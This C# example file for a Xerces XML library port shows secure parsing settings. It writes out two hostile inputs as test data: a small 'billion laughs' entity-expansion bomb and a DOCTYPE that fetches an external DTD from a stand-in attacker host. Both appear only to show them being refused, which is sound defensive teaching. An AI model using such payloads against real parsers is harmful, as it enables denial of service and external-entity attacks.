/*
 * Copyright Liquid Technologies.
 * Licensed under the Apache License, Version 2.0.
 */
// PORT-HANDWRITTEN: example 12, secure processing and limits.

using System;
using System.Xml;
using LiquidTechnologies.Xerces.SystemXml;

namespace LiquidTechnologies.Xerces.Examples
{
    /// <summary>
    /// Untrusted input: limit entity expansion ("billion laughs"), refuse DTDs, and keep the parser off the
    /// network. Each is one setting.
    /// </summary>
    public static class SecureProcessingExample
    {
        // 10 x 10 x 10 x 10 expansions of a 10-character entity; real attacks go far deeper
        private const string EntityBomb =
            "<!DOCTYPE r [" +
            "<!ENTITY a 'aaaaaaaaaa'>" +
            "<!ENTITY b '&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;'>" +
            "<!ENTITY c '&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;'>" +
            "<!ENTITY d '&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;'>]>" +
            "<r>&d;</r>";

        /// <summary>A resolver that refuses everything: no DTD, entity or schema is fetched.</summary>
        private sealed class NoNetwork : XmlResolver
        {
            public override object GetEntity(Uri absoluteUri, string role, Type ofObjectToReturn) =>
                throw new XmlException("External resources are not allowed: " + absoluteUri);
        }

        public static void Run()
        {
            // SecureProcessing: Xerces' security manager with its default limits (100,000 expansions);
            // EntityExpansionLimit sets a tighter limit.
            Try("expansion limit 500", new XercesXmlReaderSettings { SecureProcessing = true, EntityExpansionLimit = 500 }, EntityBomb);

            // DtdProcessing.Prohibit: any DOCTYPE is an error.
            Try("DTD prohibited", new XercesXmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit }, EntityBomb);

            // No network: external DTDs and entities go through the resolver, which refuses them.
            Try("no network", new XercesXmlReaderSettings { XmlResolver = new NoNetwork() },
                "<!DOCTYPE r SYSTEM 'http://attacker.example/evil.dtd'><r/>");
        }

        private static void Try(string what, XercesXmlReaderSettings settings, string xml)
        {
            try
            {
                XercesDom.LoadXml(xml, settings);
                Console.WriteLine($"{what}: parsed");
            }
            catch (XmlException e)
            {
                Console.WriteLine($"{what}: refused: {e.Message}");
            }
        }
    }
}
